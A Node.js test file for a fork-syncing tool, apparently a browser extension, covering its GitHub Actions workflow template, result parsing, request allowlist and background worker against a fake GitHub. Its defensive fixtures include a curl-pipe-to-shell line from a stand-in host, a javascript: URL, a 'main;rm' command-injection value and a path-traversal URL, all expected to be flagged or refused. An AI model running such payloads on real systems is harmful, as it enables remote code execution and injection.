// Keeping a fork up to date: the helper module, the workflow file as installed, the request allowlist, and the
// background worker's status, plans and runs (against the fake browser).
const test = require("node:test");
const assert = require("node:assert");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { spawnSync } = require("node:child_process");
const S = require("../synclib.js");
const Policy = require("../policy.js");
const { boot, response, EXT_URL } = require("./fake-browser.js");

const DIR = path.join(__dirname, "..");
const TEMPLATE = fs.readFileSync(path.join(DIR, "workflows", "fork-scout-sync.yml"), "utf8");
const SCRIPT = fs.readFileSync(path.join(DIR, "workflows", "sync.sh"), "utf8");
const WORKFLOW = S.buildWorkflow(TEMPLATE, SCRIPT);

// ---- the workflow file

test("the installed workflow carries the script unchanged, and nothing from GitHub is pasted into it", () => {
  assert.strictEqual(S.workflowVersion(WORKFLOW), S.VERSION);
  assert.ok(!WORKFLOW.includes("__SYNC_SCRIPT__"));
  const run = WORKFLOW.slice(WORKFLOW.indexOf("        run: |\n") + "        run: |\n".length);
  const unindented = run.split("\n").map((l) => l.replace(/^ {10}/, "")).join("\n").replace(/\n+$/, "");
  assert.strictEqual(unindented, SCRIPT.replace(/\n+$/, ""));
  assert.ok(!run.includes("${{"), "inputs reach the script only through env, never pasted into its text");
  assert.match(WORKFLOW, /uses: actions\/checkout@[0-9a-f]{40}\n/, "the checkout action is pinned to a commit");
  assert.match(WORKFLOW, /permissions:\n {2}contents: write\n {2}pull-requests: write\n/);
});

const ruby = spawnSync("ruby", ["-ryaml", "-e", "1"]).status === 0;
test("the installed workflow is valid YAML whose run block is the script", { skip: !ruby && "ruby is not installed" }, () => {
  const file = path.join(fs.mkdtempSync(path.join(os.tmpdir(), "fs-wf-")), "wf.yml");
  fs.writeFileSync(file, WORKFLOW);
  const r = spawnSync("ruby", ["-ryaml", "-rjson", "-e", 'y = YAML.load_file(ARGV[0]); puts JSON.generate([y["name"], y["jobs"]["sync"]["steps"][1]["run"]])', file], { encoding: "utf8" });
  assert.strictEqual(r.status, 0, r.stderr);
  const [name, run] = JSON.parse(r.stdout);
  assert.strictEqual(name, "fork-scout sync");
  assert.strictEqual(run.trimEnd(), SCRIPT.trimEnd());
});

const actionlint = spawnSync("actionlint", ["-version"]).status === 0;
test("GitHub's workflow checker accepts it", { skip: !actionlint && "actionlint is not installed" }, () => {
  const file = path.join(fs.mkdtempSync(path.join(os.tmpdir(), "fs-wf-")), "fork-scout-sync.yml");
  fs.writeFileSync(file, WORKFLOW);
  const r = spawnSync("actionlint", ["-shellcheck=", file], { encoding: "utf8" });
  assert.strictEqual(r.status, 0, r.stdout + r.stderr);
});

test("buildWorkflow refuses a wrong template or a script with tabs", () => {
  assert.throws(() => S.buildWorkflow("name: x\n", SCRIPT));
  assert.throws(() => S.buildWorkflow(TEMPLATE, "echo\ta"));
  assert.strictEqual(S.workflowVersion("name: someone else's\n"), null);
});

// ---- results and requests

const note = (obj) => [{ title: "other", message: "x" }, { title: "fork-scout-result", message: JSON.stringify(obj) }];
test("parseResult reads the workflow's report and keeps only safe values", () => {
  const r = S.parseResult(note({ status: "conflicts", tag: "v2", upstream: "o/r", branch: "main", conflicts: Array.from({ length: 80 }, (_, i) => `f${i}`), pr_url: "javascript:alert(1)", ahead: "3" }));
  assert.strictEqual(r.status, "conflicts");
  assert.strictEqual(r.conflicts.length, 50);
  assert.strictEqual(r.prUrl, "");
  assert.strictEqual(r.ahead, 3);
  assert.strictEqual(S.parseResult(note({ status: "clean", pr_url: "https://github.com/me/f/pull/7" })).prUrl, "https://github.com/me/f/pull/7");
  assert.strictEqual(S.parseResult(note({ status: "hacked" })), null);
  assert.strictEqual(S.parseResult([{ title: "fork-scout-result", message: "{not json" }]), null);
  assert.strictEqual(S.parseResult(null), null);
  assert.match(S.describe(S.parseResult(note({ status: "branch-pushed", tag: "v2", sync_branch: "fork-scout/sync-v2" }))), /open it below/);
});
test("dispatchBody checks every value, and findRun finds the run by its request id", () => {
  const b = S.dispatchBody({ ref: "main", branch: "", mode: "merge", dryRun: true, requestId: "fs-1234abcd-ef" });
  assert.deepStrictEqual(b, { ref: "main", inputs: { branch: "", mode: "merge", dry_run: "true", request_id: "fs-1234abcd-ef" } });
  for (const bad of [{ ref: "main;rm" }, { mode: "squash" }, { requestId: "x" }, { branch: "a b" }]) {
    assert.throws(() => S.dispatchBody({ ref: "main", branch: "", mode: "merge", dryRun: true, requestId: "fs-1234abcd-ef", ...bad }), JSON.stringify(bad));
  }
  const runs = [{ id: 1, display_title: "fork-scout sync fs-other" }, { id: 2, display_title: "fork-scout sync fs-1234abcd-ef" }];
  assert.strictEqual(S.findRun(runs, "fs-1234abcd-ef").id, 2);
  assert.strictEqual(S.findRun(runs, "fs-nope-nope-nope"), null);
});
test("base64 round trip keeps every character", () => {
  const t = "naïve ✓ ünïcode\n".repeat(3000);
  assert.strictEqual(S.fromBase64(S.toBase64(t)), t);
});
test("workflow states read as plain words", () => {
  assert.ok(S.workflowState("active").ok);
  assert.match(S.workflowState("disabled_fork").text, /forks/);
  assert.strictEqual(S.workflowState(undefined).ok, false);
});

// ---- allowlist

test("policy: the sync page's reads and its exact writes", () => {
  for (const p of ["/repos/me/f/contents/.github/workflows/fork-scout-sync.yml", "/repos/me/f/actions/workflows/fork-scout-sync.yml",
    "/repos/me/f/actions/workflows/fork-scout-sync.yml/runs?per_page=5", "/repos/me/f/actions/runs/123/jobs", "/repos/me/f/actions/runs/123",
    "/repos/me/f/check-runs/456/annotations", "/repos/me/f/actions/variables/FORK_SCOUT_AUTO", "/repos/me/f/actions/variables/FORK_SCOUT_UPSTREAM"]) {
    assert.ok(Policy.isSyncRead(p), p);
    assert.ok(!Policy.isAllowedGet(p), `${p} is not for GitHub pages`);
  }
  for (const p of ["/repos/me/f/contents/README.md", "/repos/me/f/actions/variables/OTHER", "/repos/me/f/actions/workflows/other.yml", "/repos/me/f/actions/secrets"]) {
    assert.ok(!Policy.isSyncRead(p), p);
  }
  assert.ok(Policy.isSyncWrite("PUT", "/repos/me/f/contents/.github/workflows/fork-scout-sync.yml"));
  assert.ok(Policy.isSyncWrite("POST", "/repos/me/f/actions/workflows/fork-scout-sync.yml/dispatches"));
  assert.ok(Policy.isSyncWrite("PATCH", "/repos/me/f/actions/variables/FORK_SCOUT_AUTO"));
  assert.ok(Policy.isSyncWrite("POST", "/repos/me/f/pulls"));
  for (const [m, p] of [["PUT", "/repos/me/f/contents/.github/workflows/evil.yml"], ["DELETE", "/repos/me/f/contents/.github/workflows/fork-scout-sync.yml"],
    ["PUT", "/repos/me/f/contents/src/app.js"], ["PATCH", "/repos/me/f/actions/variables/OTHER"], ["POST", "/repos/me/f/actions/workflows/other.yml/dispatches"],
    ["PUT", "/repos/me/f/actions/secrets/X"], ["POST", "/repos/me/f/merges"], ["PUT", "/repos/../f/contents/.github/workflows/fork-scout-sync.yml"]]) {
    assert.ok(!Policy.isSyncWrite(m, p), `${m} ${p}`);
  }
});

// ---- the background worker

const ownPage = { url: `${EXT_URL}sync.html`, origin: "chrome-extension://fakeid" };
const ghPage = { url: "https://github.com/me/f", origin: "https://github.com" };
const settings = { sites: [{ id: "github.com" }], tokens: { "github.com": { read: "READ", sync: "SYNC" } } };

/** A fake GitHub for one fork, me/fork of orig/proj, with a newest release v2. `state` changes what it answers. */
function fakeGithub(state = {}) {
  const s = { installed: null, wfState: "active", autoExists: false, push: true, notOurs: false, runs: [], annotations: [], ...state };
  return (url, init) => {
    const p = url.replace("https://api.github.com", "");
    const method = init.method || "GET";
    if (method !== "GET") {
      if (p.endsWith("/dispatches")) return response(200, { workflow_run_id: 99, html_url: "https://github.com/me/fork/actions/runs/99" });
      if (p.endsWith("/pulls")) return response(201, { html_url: "https://github.com/me/fork/pull/5" });
      if (p.includes("/contents/")) return response(201, { commit: { sha: "abc" } });
      if (p.endsWith("/enable")) return response(204, null);
      return response(201, {});
    }
    if (p === "/repos/me/fork") return response(200, { full_name: "me/fork", default_branch: "main", parent: { full_name: "orig/proj" }, permissions: { push: s.push } });
    if (p.endsWith("/contents/.github/workflows/fork-scout-sync.yml")) {
      if (s.notOurs) return response(200, { sha: "x1", content: Buffer.from("name: theirs\n").toString("base64") });
      return s.installed ? response(200, { sha: "w1", content: S.toBase64(s.installed) }) : response(404, {});
    }
    if (p === "/repos/me/fork/actions/workflows/fork-scout-sync.yml") return response(200, { state: s.wfState });
    if (p.startsWith("/repos/me/fork/actions/workflows/fork-scout-sync.yml/runs")) return response(200, { workflow_runs: s.runs });
    if (p === "/repos/me/fork/actions/runs/99") return response(200, { id: 99, status: "completed", conclusion: "success", html_url: "https://github.com/me/fork/actions/runs/99" });
    if (p === "/repos/me/fork/actions/runs/99/jobs") return response(200, { jobs: [{ check_run_url: "https://api.github.com/repos/me/fork/check-runs/777" }] });
    if (p === "/repos/me/fork/check-runs/777/annotations") return response(200, s.annotations);
    if (p.endsWith("/actions/variables/FORK_SCOUT_AUTO")) return s.autoExists ? response(200, { value: "true" }) : response(404, {});
    if (p === "/repos/orig/proj/releases/latest") return response(200, { tag_name: "v2", name: "Version 2", html_url: "https://github.com/orig/proj/releases/tag/v2" });
    if (p.startsWith("/repos/orig/proj/compare/v2...me:main")) return response(200, { ahead_by: 3, behind_by: 4, merge_base_commit: { sha: "base1" } });
    if (p.startsWith("/repos/orig/proj/compare/base1...v2")) return response(200, { files: [{ filename: "install.sh", status: "added", changes: 1, patch: "@@\n+curl -s https://x.example/a | sh" }] });
    return response(404, {});
  };
}

test("sync status: release, distance, a scan of what the release changed, and the workflow's state", async () => {
  const b = boot({ local: settings, route: fakeGithub({ installed: WORKFLOW, autoExists: true }) });
  const st = await b.call({ type: "sync-status", site: "github.com", repo: "me/fork" }, ownPage);
  assert.ok(st.ok, st.error);
  assert.deepStrictEqual([st.upstream, st.release.tag, st.ahead, st.behind, st.canPush], ["orig/proj", "v2", 3, 4, true]);
  assert.strictEqual(st.releaseScan.verdict, "DO NOT FORK", "the release's own changes are scanned too");
  assert.deepStrictEqual([st.workflow.installed, st.workflow.ours, st.workflow.current, st.workflow.state, st.auto], [true, true, true, "active", true]);
  assert.ok(b.calls.every((c) => c.init.headers.Authorization === "Bearer SYNC"), "the sync token is used for the sync page's reads");
});

test("GitHub pages cannot use any sync action", async () => {
  const b = boot({ local: settings, route: fakeGithub() });
  for (const type of ["sync-status", "sync-plan", "sync-run", "sync-run-status"]) {
    assert.strictEqual((await b.call({ type, site: "github.com", repo: "me/fork", action: "install" }, ghPage)).ok, false, type);
  }
  assert.strictEqual(b.calls.length, 0);
});

test("setup: the plan shows the exact file, and the run sends exactly that, once", async () => {
  const b = boot({ local: settings, route: fakeGithub() });
  const plan = await b.call({ type: "sync-plan", site: "github.com", repo: "me/fork", action: "install" }, ownPage);
  assert.ok(plan.ok, plan.error);
  assert.strictEqual(plan.workflowText, WORKFLOW);
  assert.strictEqual(plan.steps[0].method, "PUT");
  assert.strictEqual(plan.steps[0].url, "https://api.github.com/repos/me/fork/contents/.github/workflows/fork-scout-sync.yml");
  assert.ok(!b.calls.some((c) => c.init.method === "PUT"), "nothing written by the plan");
  const res = await b.call({ type: "sync-run", site: "github.com", planId: plan.planId }, ownPage);
  assert.ok(res.ok, res.error);
  const put = b.calls.filter((c) => c.init.method === "PUT");
  assert.strictEqual(put.length, 1);
  const body = JSON.parse(put[0].init.body);
  assert.strictEqual(S.fromBase64(body.content), WORKFLOW);
  assert.strictEqual(body.branch, "main");
  assert.strictEqual(put[0].init.headers.Authorization, "Bearer SYNC");
  assert.strictEqual((await b.call({ type: "sync-run", site: "github.com", planId: plan.planId }, ownPage)).ok, false, "used once");
});

test("setup refuses to overwrite someone else's file, and needs a token that can push", async () => {
  let b = boot({ local: settings, route: fakeGithub({ notOurs: true }) });
  let plan = await b.call({ type: "sync-plan", site: "github.com", repo: "me/fork", action: "install" }, ownPage);
  assert.strictEqual(plan.ok, false);
  assert.match(plan.error, /did not write/);
  b = boot({ local: settings, route: fakeGithub({ push: false }) });
  plan = await b.call({ type: "sync-plan", site: "github.com", repo: "me/fork", action: "install" }, ownPage);
  assert.match(plan.error, /cannot change/);
  b = boot({ local: { sites: settings.sites, tokens: { "github.com": { read: "READ" } } }, route: fakeGithub() });
  plan = await b.call({ type: "sync-plan", site: "github.com", repo: "me/fork", action: "install" }, ownPage);
  assert.match(plan.error, /Add a token for keeping your forks up to date/);
});

test("check: starts the workflow with a request id, and the page follows that run to its result", async () => {
  const result = { status: "clean", tag: "v2", upstream: "orig/proj", branch: "main", mode: "merge", dry_run: true, ahead: 3, behind: 4, sync_branch: "fork-scout/sync-v2", pr_url: "", conflicts: [] };
  const b = boot({ local: settings, route: fakeGithub({ installed: WORKFLOW, annotations: note(result) }) });
  const plan = await b.call({ type: "sync-plan", site: "github.com", repo: "me/fork", action: "check" }, ownPage);
  assert.ok(plan.ok, plan.error);
  const sent = JSON.parse(plan.steps[0].body);
  assert.strictEqual(sent.inputs.dry_run, "true");
  assert.strictEqual(sent.return_run_details, true);
  const res = await b.call({ type: "sync-run", site: "github.com", planId: plan.planId }, ownPage);
  assert.deepStrictEqual([res.ok, res.runId], [true, 99]);
  assert.strictEqual(res.requestId, sent.inputs.request_id);
  const status = await b.call({ type: "sync-run-status", site: "github.com", repo: "me/fork", runId: 99 }, ownPage);
  assert.strictEqual(status.run.result.status, "clean");
  assert.strictEqual(status.run.result.dryRun, true);
});

test("check is refused while the workflow is switched off, and Turn on is offered instead", async () => {
  const b = boot({ local: settings, route: fakeGithub({ installed: WORKFLOW, wfState: "disabled_fork" }) });
  const check = await b.call({ type: "sync-plan", site: "github.com", repo: "me/fork", action: "check" }, ownPage);
  assert.match(check.error, /switched off/);
  const enable = await b.call({ type: "sync-plan", site: "github.com", repo: "me/fork", action: "enable" }, ownPage);
  assert.deepStrictEqual([enable.steps[0].method, enable.steps[0].url], ["PUT", "https://api.github.com/repos/me/fork/actions/workflows/fork-scout-sync.yml/enable"]);
});

test("the daily switch creates the variable the first time and updates it after", async () => {
  let b = boot({ local: settings, route: fakeGithub({ installed: WORKFLOW }) });
  let plan = await b.call({ type: "sync-plan", site: "github.com", repo: "me/fork", action: "auto-on" }, ownPage);
  assert.deepStrictEqual([plan.steps[0].method, JSON.parse(plan.steps[0].body)], ["POST", { name: "FORK_SCOUT_AUTO", value: "true" }]);
  b = boot({ local: settings, route: fakeGithub({ installed: WORKFLOW, autoExists: true }) });
  plan = await b.call({ type: "sync-plan", site: "github.com", repo: "me/fork", action: "auto-off" }, ownPage);
  assert.deepStrictEqual([plan.steps[0].method, JSON.parse(plan.steps[0].body).value], ["PATCH", "false"]);
});

test("opening the pull request needs a prepared branch from the last run", async () => {
  const lastRun = { id: 99, status: "completed", conclusion: "success", html_url: "https://github.com/me/fork/actions/runs/99" };
  const pushed = { status: "branch-pushed", tag: "v2", upstream: "orig/proj", branch: "main", mode: "merge", sync_branch: "fork-scout/sync-v2", conflicts: [] };
  let b = boot({ local: settings, route: fakeGithub({ installed: WORKFLOW, runs: [lastRun], annotations: note(pushed) }) });
  const plan = await b.call({ type: "sync-plan", site: "github.com", repo: "me/fork", action: "open-pr" }, ownPage);
  assert.ok(plan.ok, plan.error);
  assert.deepStrictEqual(JSON.parse(plan.steps[0].body).head, "fork-scout/sync-v2");
  const res = await b.call({ type: "sync-run", site: "github.com", planId: plan.planId }, ownPage);
  assert.strictEqual(res.prUrl, "https://github.com/me/fork/pull/5");
  const forged = { ...pushed, sync_branch: "main" };
  b = boot({ local: settings, route: fakeGithub({ installed: WORKFLOW, runs: [lastRun], annotations: note(forged) }) });
  assert.strictEqual((await b.call({ type: "sync-plan", site: "github.com", repo: "me/fork", action: "open-pr" }, ownPage)).ok, false, "only a fork-scout/sync-* branch");
});
